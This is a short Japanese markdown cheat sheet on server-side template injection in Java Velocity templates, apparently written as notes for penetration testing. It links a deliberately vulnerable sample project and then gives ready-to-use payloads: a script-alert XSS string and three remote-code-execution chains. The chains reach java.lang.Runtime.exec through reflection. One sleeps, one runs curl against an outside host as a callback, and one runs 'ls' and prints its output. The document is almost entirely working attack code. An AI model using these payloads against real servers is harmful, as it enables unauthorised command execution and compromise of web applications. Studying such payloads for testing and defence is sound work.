# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（Java Velocity)

- https://github.com/DiogoMRSilva/websitesVulnerableToSSTI/tree/master/java/Velocity

## 攻撃する方法

### XSS

`#set($xss = '<script>alert(1);</script>') $xss`

### RCE
`#set($s="")#set($stringClass=$s.getClass())#set($runtime=$stringClass.forName("java.lang.Runtime").getRuntime())#set($process=$runtime.exec("sleep 10"))#set($null=$process.waitFor())`

`#set($s="")#set($stringClass=$s.getClass())#set($runtime=$stringClass.forName("java.lang.Runtime").getRuntime())#set($process=$runtime.exec("curl http://bogus.jp/access.php?rce"))#set($null=$process.waitFor())`

`#set($s="")#set($stringClass=$s.getClass())#set($stringBuilderClass=$stringClass.forName("java.lang.StringBuilder"))#set($inputStreamClass=$stringClass.forName("java.io.InputStream"))#set($readerClass=$stringClass.forName("java.io.Reader"))#set($inputStreamReaderClass=$stringClass.forName("java.io.InputStreamReader"))#set($bufferedReaderClass=$stringClass.forName("java.io.BufferedReader"))#set($collectorsClass=$stringClass.forName("java.util.stream.Collectors"))#set($systemClass=$stringClass.forName("java.lang.System"))#set($stringBuilderConstructor=$stringBuilderClass.getConstructor())#set($inputStreamReaderConstructor=$inputStreamReaderClass.getConstructor($inputStreamClass))#set($bufferedReaderConstructor=$bufferedReaderClass.getConstructor($readerClass))#set($runtime=$stringClass.forName("java.lang.Runtime").getRuntime())#set($process=$runtime.exec("ls"))#set($null=$process.waitFor())#set($inputStream=$process.getInputStream())#set($inputStreamReader=$inputStreamReaderConstructor.newInstance($inputStream))#set($bufferedReader=$bufferedReaderConstructor.newInstance($inputStreamReader))#set($stringBuilder=$stringBuilderConstructor.newInstance())#set($output=$bufferedReader.lines().collect($collectorsClass.joining($systemClass.lineSeparator())))$output`

## 参考

https://antgarsil.github.io/posts/velocity/
